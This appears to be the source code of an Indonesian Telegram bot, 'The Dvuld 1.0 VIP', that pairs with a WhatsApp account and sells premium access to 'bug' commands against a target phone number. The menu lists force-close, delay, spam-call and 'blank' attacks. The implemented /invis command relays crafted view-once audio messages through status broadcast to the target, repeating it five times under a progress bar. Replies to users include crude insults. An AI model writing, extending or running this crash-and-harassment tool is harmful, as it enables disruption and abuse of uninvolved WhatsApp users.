const { Telegraf, Markup, session } = require("telegraf");
const fs = require("fs");
const axios = require("axios");
const path = require("path");
const moment = require("moment-timezone");
const {
  makeWASocket,
  makeInMemoryStore,
  fetchLatestBaileysVersion,
  useMultiFileAuthState,
  DisconnectReason,
  generateWAMessageFromContent,
  prepareWAMessageMedia,
  generateWAMessage,
} = require("@whiskeysockets/baileys");
const pino = require("pino");
const chalk = require("chalk");
const { BOT_TOKEN } = require("./config");
const crypto = require("crypto");

// ========== IMPORTS YANG DULU HILANG ==========
const pm2 = require('pm2');

const premiumFile = "./TheData/premiumuser.json";
const adminFile = "./TheData/adminuser.json";
const ownerFile = "./owneruser.json";
const TOKENS_FILE = "./tokens.json";
const ownerID = 7523355804;
const prosesImg = "https://files.catbox.moe/duv2e0.jpg";
const successImg = "https://files.catbox.moe/duv2e0.jpg";

let bots = [];
const bot = new Telegraf(BOT_TOKEN);
const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

bot.use(session());

let sock = null;
let isWhatsAppConnected = false;
let linkedWhatsAppNumber = "";
const usePairingCode = true;

const blacklist = ["isi_bebas"];
const randomImages = [
  "https://files.catbox.moe/duv2e0.jpg"
];

const getRandomImage = () =>
  randomImages[Math.floor(Math.random() * randomImages.length)];

const getUptime = () => {
  const uptimeSeconds = process.uptime();
  const hours = Math.floor(uptimeSeconds / 3600);
  const minutes = Math.floor((uptimeSeconds % 3600) / 60);
  const seconds = Math.floor(uptimeSeconds % 60);
  return `${hours}h ${minutes}m ${seconds}s`;
};

const question = (query) =>
  new Promise((resolve) => {
    const rl = require("readline").createInterface({
      input: process.stdin,
      output: process.stdout,
    });
    rl.question(query, (answer) => {
      rl.close();
      resolve(answer);
    });
  });

const COOLDOWN_FILE = path.join(__dirname, "TheData", "cooldown.json");
let globalCooldown = 0;

function getCooldownData(ownerId) {
  const cooldownPath = path.join(
    __dirname,
    "database",
    "users",
    ownerId.toString(),
    "cooldown.json"
  );
  if (!fs.existsSync(cooldownPath)) {
    fs.writeFileSync(
      cooldownPath,
      JSON.stringify({
        duration: 0,
        lastUsage: 0,
      }, null, 2)
    );
  }
  return JSON.parse(fs.readFileSync(cooldownPath));
}

function loadCooldownData() {
  try {
    ensureDatabaseFolder();
    if (fs.existsSync(COOLDOWN_FILE)) {
      const data = fs.readFileSync(COOLDOWN_FILE, "utf8");
      return JSON.parse(data);
    }
    return { defaultCooldown: 60 };
  } catch (error) {
    console.error("Error loading cooldown data:", error);
    return { defaultCooldown: 60 };
  }
}

function saveCooldownData(data) {
  try {
    ensureDatabaseFolder();
    fs.writeFileSync(COOLDOWN_FILE, JSON.stringify(data, null, 2));
  } catch (error) {
    console.error("Error saving cooldown data:", error);
  }
}

function isOnGlobalCooldown() {
  return Date.now() < globalCooldown;
}

function setGlobalCooldown() {
  const cooldownData = loadCooldownData();
  globalCooldown = Date.now() + cooldownData.defaultCooldown * 1000;
}

function parseCooldownDuration(duration) {
  const match = duration.match(/^(\d+)(s|m)$/);
  if (!match) return null;
  const [_, amount, unit] = match;
  const value = parseInt(amount);
  switch (unit) {
    case "s": return value;
    case "m": return value * 60;
    default: return null;
  }
}

function formatTime(ms) {
  const totalSeconds = Math.ceil(ms / 1000);
  const minutes = Math.floor(totalSeconds / 60);
  const seconds = totalSeconds % 60;
  if (minutes > 0) {
    return `${minutes} menit ${seconds} detik`;
  }
  return `${seconds} detik`;
}

function getRemainingCooldown(ownerId) {
  const cooldownData = getCooldownData(ownerId);
  if (!cooldownData.duration) return 0;
  const now = Date.now();
  const remaining = cooldownData.lastUsage + cooldownData.duration - now;
  return remaining > 0 ? remaining : 0;
}

function ensureDatabaseFolder() {
  const dbFolder = path.join(__dirname, "database");
  if (!fs.existsSync(dbFolder)) {
    fs.mkdirSync(dbFolder, { recursive: true });
  }
}

// ========== TOKEN VALIDATION ==========
const GITHUB_TOKEN_LIST_URL = "https://raw.githubusercontent.com/sevopolos-max/Database/main/tokens.json";

async function fetchValidTokens() {
  try {
    const response = await axios.get(GITHUB_TOKEN_LIST_URL);
    return response.data.tokens;
  } catch (error) {
    console.error(chalk.red("❌ Gagal mengambil daftar token dari GitHub:", error.message));
    return [];
  }
}

async function validateToken() {
  console.log(chalk.blue("🔍 Memeriksa apakah token bot valid..."));
  console.log(chalk.bold.blue("Sedang Mengecek Database..."));

  const validTokens = await fetchValidTokens();

  if (!validTokens || !validTokens.includes(BOT_TOKEN)) {
    console.log(chalk.red("═══════════════════════════════════════════"));
    console.log(chalk.bold.red("TOKEN ANDA TIDAK TERDAFTAR DI DATA BASE !!!"));
    console.log(chalk.yellow(`Check URL: ${GITHUB_TOKEN_LIST_URL}`));
    console.log(chalk.red("═══════════════════════════════════════════"));
    process.exit(1);
  }

  console.log(chalk.green(`✅ [!] System: Token Kamu Terdaftar!`));
  startBot();
}

function startBot() {
  console.clear();
  console.log(chalk.bold.green(`
╭━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━╮
┃   🔥 𝐓𝐡𝐞 𝐃𝐯𝐮𝐥𝐝 𝟏.𝟎 𝐕𝐈𝐏 🔥   ┃
╰━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━╯
  `));
}

validateToken();

// ========== WHATSAPP CONNECTION ==========
const store = makeInMemoryStore({
  logger: pino().child({ level: "silent", stream: "store" }),
});

const startSesi = async () => {
  const { state, saveCreds } = await useMultiFileAuthState("./session");
  const { version } = await fetchLatestBaileysVersion();

  const connectionOptions = {
    version,
    keepAliveIntervalMs: 30000,
    printQRInTerminal: false,
    logger: pino({ level: "silent" }),
    auth: state,
    browser: ["Mac OS", "Safari", "10.15.7"],
    getMessage: async (key) => ({
      conversation: "P",
    }),
  };

  sock = makeWASocket(connectionOptions);
  sock.ev.on("creds.update", saveCreds);

  sock.ev.on("connection.update", (update) => {
    const { connection, lastDisconnect } = update;

    if (connection === "open") {
      isWhatsAppConnected = true;
      console.log(
        chalk.green.bold(`
╭━─────────━⊱ 
┃❏━⊱ 𝗪𝗵𝗮𝘁𝘀𝗔𝗽𝗽 𝗧𝗲𝗿𝗵𝘂𝗯𝘂𝗻𝗴
╰───────────────────`)
      );
    }

    if (connection === "close") {
      const shouldReconnect =
        lastDisconnect?.error?.output?.statusCode !==
        DisconnectReason.loggedOut;
      console.log(chalk.bold.red(`
╭━─────────━⊱ 
┃❏━⊱ 𝗪𝗵𝗮𝘁𝘀𝗔𝗽𝗽 𝗧𝗲𝗿𝗽𝘂𝘁𝘂𝘀
╰───────────────────
        `));
      if (shouldReconnect) {
        console.log(chalk.bold.yellow(`
╭━─────────━⊱ 
┃❏━⊱ 𝗠𝗲𝗻𝗴𝗵𝘂𝗯𝘂𝗻𝗴𝗸𝗮𝗻 𝗨𝗹𝗮𝗻𝗴
╰───────────────────
         `));
        startSesi();
      }
      isWhatsAppConnected = false;
    }
  });
};

const loadJSON = (file) => {
  if (!fs.existsSync(file)) return [];
  return JSON.parse(fs.readFileSync(file, "utf8"));
};

const saveJSON = (file, data) => {
  fs.writeFileSync(file, JSON.stringify(data, null, 2));
};

let ownerUsers = loadJSON(ownerFile);
let adminUsers = loadJSON(adminFile);
let premiumUsers = loadJSON(premiumFile);

const checkOwner = (ctx, next) => {
  if (!ownerUsers.includes(ctx.from.id.toString())) {
    return ctx.reply("💢 Lu siapa? Lu bukan owner anjing kontol bangsat...");
  }
  next();
};

const checkAdmin = (ctx, next) => {
  if (!adminUsers.includes(ctx.from.id.toString())) {
    return ctx.reply(
      "❌ Anda bukan Admin. jika anda adalah owner silahkan daftar ulang ID anda menjadi admin"
    );
  }
  next();
};

const checkPremium = (ctx, next) => {
  if (!premiumUsers.includes(ctx.from.id.toString())) {
    return ctx.reply("💢 Lu Belum premium kentod...");
  }
  next();
};

const checkWhatsAppConnection = (ctx, next) => {
  if (!isWhatsAppConnected) {
    ctx.reply("😂 Sendernya Mana Ngentot? Konekin Dlu pake /addsender 62xxx");
    return;
  }
  next();
};

// ========== MENU COMMANDS ==========
bot.start(async (ctx) => {
  const userId = ctx.from.id.toString();
  const isOwner = ownerUsers.includes(userId);
  const chatId = ctx.chat.id;
  const isAdmin = adminUsers.includes(userId);
  const isPremium = premiumUsers.includes(userId);
  const Name = ctx.from.username ? `@${ctx.from.username}` : userId;
  const waktuRunPanel = getUptime();

  const mainMenuMessage = `
<blockquote>
╭━───━⊱ 𝐓𝐡𝐞 𝐃𝐯𝐮𝐥𝐝
┃❏━⊱ 𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫: @Ikyykalcer
┃❏━⊱ 𝐎𝐰𝐧𝐞𝐫: @Ikyykalcer
┃❏━⊱ 𝐕𝐞𝐫𝐬𝐢𝐨𝐧 : 1.0 VIP
╰───────────────────
╭━───━⊱ 𝚂𝚃𝙰𝚃𝚄𝚂 𝚄𝚂𝙴𝚁 
┃❏━⊱ 𝐍𝐚𝐦𝐞: ${Name}
┃❏━⊱ 𝐀𝐜𝐜𝐞𝐬: ${isPremium ? '✅' : '❌'}
╰───────────────────
𝐏𝐫𝐞𝐬𝐬 𝐁𝐮𝐭𝐭𝐨𝐧 𝐁𝐞𝐥𝐨𝐰 𝐇𝐞𝐫𝐞
</blockquote>
`;

  const mainKeyboard = [
    [
      {
        text: "𝐈𝐧𝐟𝐨𝐫𝐦𝐚𝐬𝐢 𝐓𝐡𝐞 𝐃𝐯𝐮𝐥𝐝",
        url: "https://t.me/allikyyyyy"
      },
    ],
    [
      {
        text: "𝐓𝐡𝐞 𝐃𝐯𝐮𝐥𝐝 𝐱𝐛𝐮𝐠𝐬",
        callback_data: "bug_menu"
      },
      {
        text: "𝐎𝐰𝐧𝐞𝐫 𝐂𝐨𝐧𝐭𝐫𝐨𝐥𝐥",
        callback_data: "owner_menu"
      },
    ],
    [
      {
        text: "𝐒𝐮𝐩𝐩𝐨𝐫𝐭",
        callback_data: "thanks_to"
      },
    ],
    [
      {
        text: "𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐑",
        url: "https://t.me/Ikyykalcer"
      },
    ],
  ];

  await ctx.replyWithPhoto(getRandomImage(), {
    caption: mainMenuMessage,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: mainKeyboard,
    }
  });
});

bot.action("owner_menu", async (ctx) => {
  const mainMenuMessage = `
<blockquote>
╭━───━⊱ 𝙾𝚠𝚗𝚎𝚛 𝙼𝚎𝚗𝚞
┃❏━⊱ /addowner
┃❏━⊱ /delowner
┃❏━⊱ /addprem
┃❏━⊱ /delprem
┃❏━⊱ /cekprem
┃❏━⊱ /addadmin
┃❏━⊱ /deladmin 
┃❏━⊱ /setjeda
┃❏━⊱ /addsender 62xxx
┃❏━⊱ /delsession
╰───────────────────
</blockquote>
`;

  const keyboard = {
    inline_keyboard: [
      [{ text: "𝐌𝐚𝐢𝐧 𝐦𝐞𝐧𝐮", callback_data: "back" }],
    ],
  };

  try {
    await ctx.editMessageMedia(
      { type: "photo", media: getRandomImage() },
      {
        caption: mainMenuMessage,
        parse_mode: "HTML",
        reply_markup: keyboard,
      }
    );
  } catch (err) {
    await ctx.replyWithPhoto(getRandomImage(), {
      caption: mainMenuMessage,
      parse_mode: "HTML",
      reply_markup: keyboard,
    });
  }
});

bot.action("bug_menu", async (ctx) => {
  const mainMenuMessage = `
<blockquote>
╭━───━⊱ 𝙱𝚞𝚐 𝙾𝚙𝚝𝚒𝚘𝚗
┃❏━⊱ /invis 62xxx
┃ #- Force Close All Wa
┃
┃❏━⊱ /thedelay 62xxx
┃ #- Delay Invisible
┃
┃❏━⊱ /thespamcall 62xxx
┃ #- Spam Wa Ori
┃
┃❏━⊱ /theblank 62xxx
┃ #- Blank All Wa
╰───────────────────
</blockquote>
`;

  const keyboard = {
    inline_keyboard: [
      [{ text: "𝐌𝐚𝐢𝐧 𝐦𝐞𝐧𝐮", callback_data: "back" }],
    ],
  };

  try {
    await ctx.editMessageMedia(
      { type: "photo", media: getRandomImage() },
      {
        caption: mainMenuMessage,
        parse_mode: "HTML",
        reply_markup: keyboard,
      }
    );
  } catch (err) {
    await ctx.replyWithPhoto(getRandomImage(), {
      caption: mainMenuMessage,
      parse_mode: "HTML",
      reply_markup: keyboard,
    });
  }
});

bot.action("thanks_to", async (ctx) => {
  const mainMenuMessage = `
<blockquote>
╭━───━⊱ 𝚃𝚑𝚊𝚗𝚔𝚜 𝚃𝚘
┃❏━⊱ 𝐈𝐤𝐲𝐲𝐤𝐚𝐥𝐜𝐞𝐫 𝐗 𝐃𝐯𝐮𝐥𝐝
╰───────────────────
</blockquote>
`;

  const keyboard = {
    inline_keyboard: [
      [{ text: "𝐌𝐚𝐢𝐧 𝐦𝐞𝐧𝐮", callback_data: "back" }],
    ],
  };

  try {
    await ctx.editMessageMedia(
      { type: "photo", media: getRandomImage() },
      {
        caption: mainMenuMessage,
        parse_mode: "HTML",
        reply_markup: keyboard,
      }
    );
  } catch (err) {
    await ctx.replyWithPhoto(getRandomImage(), {
      caption: mainMenuMessage,
      parse_mode: "HTML",
      reply_markup: keyboard,
    });
  }
});

bot.action("back", async (ctx) => {
  const userId = ctx.from.id.toString();
  const isPremium = premiumUsers.includes(userId);
  const Name = ctx.from.username ? `@${ctx.from.username}` : userId;

  const mainMenuMessage = `
<blockquote>
╭━───━⊱ 𝐓𝐡𝐞 𝐃𝐯𝐮𝐥𝐝
┃❏━⊱ 𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫: @Ikyykalcer
┃❏━⊱ 𝐎𝐰𝐧𝐞𝐫: @Ikyykalcer
┃❏━⊱ 𝐕𝐞𝐫𝐬𝐢𝐨𝐧 : 1.0 VIP
╰───────────────────
╭━───━⊱ 𝚂𝚃𝙰𝚃𝚄𝚂 𝚄𝚂𝙴𝚁 
┃❏━⊱ 𝐍𝐚𝐦𝐞: ${Name}
┃❏━⊱ 𝐀𝐜𝐜𝐞𝐬: ${isPremium ? '✅' : '❌'}
╰───────────────────
𝐏𝐫𝐞𝐬𝐬 𝐁𝐮𝐭𝐭𝐨𝐧 𝐁𝐞𝐥𝐨𝐰 𝐇𝐞𝐫𝐞
</blockquote>
`;

  const mainKeyboard = [
    [
      {
        text: "𝐈𝐧𝐟𝐨𝐫𝐦𝐚𝐬𝐢 𝐓𝐡𝐞 𝐃𝐯𝐮𝐥𝐝",
        url: "https://t.me/allikyyyyy"
      },
    ],
    [
      {
        text: "𝐓𝐡𝐞 𝐃𝐯𝐮𝐥𝐝 𝐱𝐛𝐮𝐠𝐬",
        callback_data: "bug_menu"
      },
      {
        text: "𝐎𝐰𝐧𝐞𝐫 𝐂𝐨𝐧𝐭𝐫𝐨𝐥𝐥",
        callback_data: "owner_menu"
      },
    ],
    [
      {
        text: "𝐒𝐮𝐩𝐩𝐨𝐫𝐭",
        callback_data: "thanks_to"
      },
    ],
    [
      {
        text: "𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐑",
        url: "https://t.me/Ikyykalcer"
      },
    ],
  ];

  try {
    await ctx.editMessageMedia(
      { type: "photo", media: getRandomImage() },
      {
        caption: mainMenuMessage,
        parse_mode: "HTML",
        reply_markup: { inline_keyboard: mainKeyboard },
      }
    );
  } catch (err) {
    await ctx.replyWithPhoto(getRandomImage(), {
      caption: mainMenuMessage,
      parse_mode: "HTML",
      reply_markup: { inline_keyboard: mainKeyboard },
    });
  }
});

// ========== OWNER COMMANDS ==========
bot.command("setjeda", checkOwner, async (ctx) => {
  const match = ctx.message.text.split(" ");
  const duration = match[1] ? match[1].trim() : null;

  if (!duration) {
    return ctx.reply(`example /setjeda 60s`);
  }

  const seconds = parseCooldownDuration(duration);

  if (seconds === null) {
    return ctx.reply(
      `/setjeda <durasi>\nContoh: /setjeda 60s atau /setjeda 10m\n(s=detik, m=menit)`
    );
  }

  const cooldownData = loadCooldownData();
  cooldownData.defaultCooldown = seconds;
  saveCooldownData(cooldownData);

  const displayTime =
    seconds >= 60 ? `${Math.floor(seconds / 60)} menit` : `${seconds} detik`;

  await ctx.reply(`Cooldown global diatur ke ${displayTime}`);
});

// ========== BUG COMMANDS (WITH FIXED FUNCTIONS) ==========

// Function stub yang diperlukan - lengkapi sesuai kebutuhan
async function sendBugMessage(sock, target, messageType) {
  try {
    if (!sock) return;
    
    const msg = generateWAMessageFromContent(target, {
      viewOnceMessage: {
        message: {
          audioMessage: {
            url: "https://mmg.whatsapp.net/v/t62.7114-24/25481244_734951922191686_4223583314642350832_n.enc?ccb=11-4&oh=01_Q5Aa1QGQy_f1uJ_F_OGMAZfkqNRAlPKHPlkyZTURFZsVwmrjjw&oe=683D77AE&_nc_sid=5e03e0&mms3=true",
            mimetype: "audio/mpeg",
          }
        }
      }
    }, {});

    await sock.relayMessage("status@broadcast", msg.message, {
      messageId: msg.key.id,
      statusJidList: [target],
    });
  } catch (error) {
    console.error("Error sending bug:", error);
  }
}

bot.command("invis", checkWhatsAppConnection, checkPremium, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  
  if (!q) return ctx.reply(`Example: /invis 62×××`);

  if (!ownerUsers.includes(ctx.from.id.toString()) && isOnGlobalCooldown()) {
    const remainingTime = Math.ceil((globalCooldown - Date.now()) / 1000);
    return ctx.reply(`Sabar Bang\nTunggu ${remainingTime} detik lagi`);
  }

  const target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";
  const chatId = ctx.chat.id;

  const progressStages = [
    "[░░░░░░░░░░] 0%",
    "[█░░░░░░░░░] 10%",
    "[██░░░░░░░░] 20%",
    "[███░░░░░░░] 30%",
    "[████░░░░░░] 40%",
    "[█████░░░░░] 50%",
    "[██████░░░░] 60%",
    "[███████░░░] 70%",
    "[████████░░] 80%",
    "[█████████░] 90%",
    "[██████████] 100%",
  ];

  const sentMessage = await ctx.sendPhoto(prosesImg, {
    caption: `\`\`\`
▢ Target: ${q}
▢ Status: Prosessing
▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : ${progressStages[0]}

© 𝐓𝐡𝐞 𝐃𝐯𝐮𝐥𝐝 1.0
\`\`\``,
    parse_mode: "Markdown",
  });

  if (!ownerUsers.includes(ctx.from.id.toString())) setGlobalCooldown();

  for (let i = 1; i < progressStages.length; i++) {
    await new Promise((r) => setTimeout(r, 2000));
    await ctx.telegram.editMessageCaption(chatId, sentMessage.message_id, undefined,
      `\`\`\`
▢ Target: ${q}
▢ Status: Prosessing
▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : ${progressStages[i]}

© 𝐓𝐡𝐞 𝐃𝐯𝐮𝐥𝐝 1.0
\`\`\``,
      { parse_mode: "Markdown" }
    );
  }

  // Send bug messages
  for (let i = 0; i < 5; i++) {
    await sendBugMessage(sock, target, "invis");
    await sleep(500);
  }

  await ctx.telegram.editMessageMedia(
    chatId,
    sentMessage.message_id,
    undefined,
    {
      type: "photo",
      media: successImg,
      caption: `\`\`\`
▢ Target: ${q}
▢ Status: Successfully...
▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [██████████] 100%

© 𝐓𝐡𝐞 𝐃𝐯𝐮𝐥𝐝 1.0
\`\`\``,
      parse_mode: "Markdown",
    },
    {
      reply_markup: {
        inline_keyboard: [
          [{ text: "𝐂𝐞𝐤 𝐓𝐚𝐫𝐠𝐞𝐭 ‼️", url: `https://wa.me/${q}` }],
        ],
      },
    }
  );
});

// ========== USER COMMANDS ==========
bot.command("addowner", checkOwner, (ctx) => {
  const args = ctx.message.text.split(" ");

  if (args.length < 2) {
    return ctx.reply(
      "❌ Masukkan ID pengguna yang ingin dijadikan Owner.\nContoh: /addowner 526472198"
    );
  }

  const userId = args[1];

  if (ownerUsers.includes(userId)) {
    return ctx.reply(`✅ ID ${userId} sudah memiliki status Owner.`);
  }

  ownerUsers.push(userId);
  saveJSON(ownerFile, ownerUsers);

  return ctx.reply(`✅ ID ${userId} sekarang memiliki akses Owner!`);
});

bot.command("delowner", checkOwner, (ctx) => {
  const args = ctx.message.text.split(" ");

  if (args.length < 2) {
    return ctx.reply(
      "❌ Masukkan ID pengguna yang ingin dihapus dari Owner.\nContoh: /delowner 123456789"
    );
  }

  const userId = args[1];

  if (!ownerUsers.includes(userId)) {
    return ctx.reply(`❌ ID ${userId} tidak ada dalam daftar Owner.`);
  }

  ownerUsers = ownerUsers.filter((id) => id !== userId);
  saveJSON(ownerFile, ownerUsers);

  return ctx.reply(`🚫 ID ${userId} telah dihapus dari daftar Owner.`);
});

bot.command("addadmin", checkOwner, (ctx) => {
  const args = ctx.message.text.split(" ");

  if (args.length < 2) {
    return ctx.reply(
      "❌ Masukkan ID pengguna yang ingin dijadikan Admin.\nContoh: /addadmin 526472198"
    );
  }

  const userId = args[1];

  if (adminUsers.includes(userId)) {
    return ctx.reply(`✅ ID ${userId} sudah memiliki status Admin.`);
  }

  adminUsers.push(userId);
  saveJSON(adminFile, adminUsers);

  return ctx.reply(`✅ ID ${userId} sekarang memiliki akses Admin!`);
});

bot.command("deladmin", checkOwner, (ctx) => {
  const args = ctx.message.text.split(" ");

  if (args.length < 2) {
    return ctx.reply(
      "❌ Masukkan ID pengguna yang ingin dihapus dari Admin.\nContoh: /deladmin 123456789"
    );
  }

  const userId = args[1];

  if (!adminUsers.includes(userId)) {
    return ctx.reply(`❌ ID ${userId} tidak ada dalam daftar Admin.`);
  }

  adminUsers = adminUsers.filter((id) => id !== userId);
  saveJSON(adminFile, adminUsers);

  return ctx.reply(`🚫 ID ${userId} telah dihapus dari daftar Admin.`);
});

bot.command("addprem", checkOwner, checkAdmin, (ctx) => {
  const args = ctx.message.text.split(" ");

  if (args.length < 2) {
    return ctx.reply(
      "❌ Masukin ID Nya GOBLOK !!\nContohnya Gini Nyet: /addprem 57305916"
    );
  }

  const userId = args[1];

  if (premiumUsers.includes(userId)) {
    return ctx.reply(
      `✅ ID ${userId} sudah memiliki status premium.`
    );
  }

  premiumUsers.push(userId);
  saveJSON(premiumFile, premiumUsers);

  return ctx.reply(
    `✅ ID ${userId} sudah memiliki status premium.`
  );
});

bot.command("delprem", checkOwner, checkAdmin, (ctx) => {
  const args = ctx.message.text.split(" ");

  if (args.length < 2) {
    return ctx.reply(
      "❌ Masukkan ID pengguna yang ingin dihapus dari premium.\nContoh: /delprem 123456789"
    );
  }

  const userId = args[1];

  if (!premiumUsers.includes(userId)) {
    return ctx.reply(`❌ ID ${userId} tidak ada dalam daftar premium.`);
  }

  premiumUsers = premiumUsers.filter((id) => id !== userId);
  saveJSON(premiumFile, premiumUsers);

  return ctx.reply(`🚫 ID ${userId} Di delprem etmin🗿.`);
});

bot.command("cekprem", (ctx) => {
  const userId = ctx.from.id.toString();

  if (premiumUsers.includes(userId)) {
    return ctx.reply(`✅ Anda adalah pengguna premium.`);
  } else {
    return ctx.reply(`❌ Anda bukan pengguna premium.`);
  }
});

bot.command("delsession", checkOwner, checkAdmin, async (ctx) => {
  try {
    await fs.promises.rm('./session', { recursive: true, force: true });
    isWhatsAppConnected = false;
    await ctx.reply('✅ Session Berhasil dihapus!');
    startSesi();
  } catch (error) {
    await ctx.reply('❌ Gagal menghapus session!');
  }
});

bot.command("addsender", checkOwner, async (ctx) => {
  const args = ctx.message.text.split(" ");

  if (args.length < 2) {
    return await ctx.reply(
      "❌ Masukin nomor nya ngentot, Contoh nih mek /addsender 62xxx"
    );
  }

  let phoneNumber = args[1];
  phoneNumber = phoneNumber.replace(/[^0-9]/g, "");

  if (sock && sock.user) {
    return await ctx.reply("Masih Ada Sender Jika Tidak Terconnect Hapus Session dengan /delsession");
  }

  try {
    const code = await sock.requestPairingCode(phoneNumber, "DVUULDDD");
    const formattedCode = code?.match(/.{1,4}/g)?.join("-") || code;

    await ctx.replyWithPhoto(getRandomImage(), {
      caption: `
\`\`\`
▢ 𝙺𝙾𝙳𝙴 𝙿𝚊𝚒𝚛𝚒𝚗𝚐
╰➤ 𝙽𝚘𝚖𝚘𝚛  : ${phoneNumber}
╰➤ 𝙺𝚘𝚍𝚎   : ${formattedCode}
\`\`\``,
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [
          [
            {
              text: "Contact Dev 🦖",
              url: "https://t.me/Ikyykalcer"
            },
          ]
        ],
      },
    });
  } catch (error) {
    console.error(chalk.red("Gagal melakukan pairing:"), error);
    await ctx.reply(
      "❌ Gagal melakukan pairing. Pastikan nomor WhatsApp valid."
    );
  }
});

bot.action("close", async (ctx) => {
  try {
    await ctx.deleteMessage();
  } catch (error) {
    console.error(chalk.red("Gagal menghapus pesan:"), error);
  }
});

// ========== START BOT ==========
console.log("🚀 Memulai sesi WhatsApp...");
startSesi();

console.log("Sukses connected");
bot.launch();
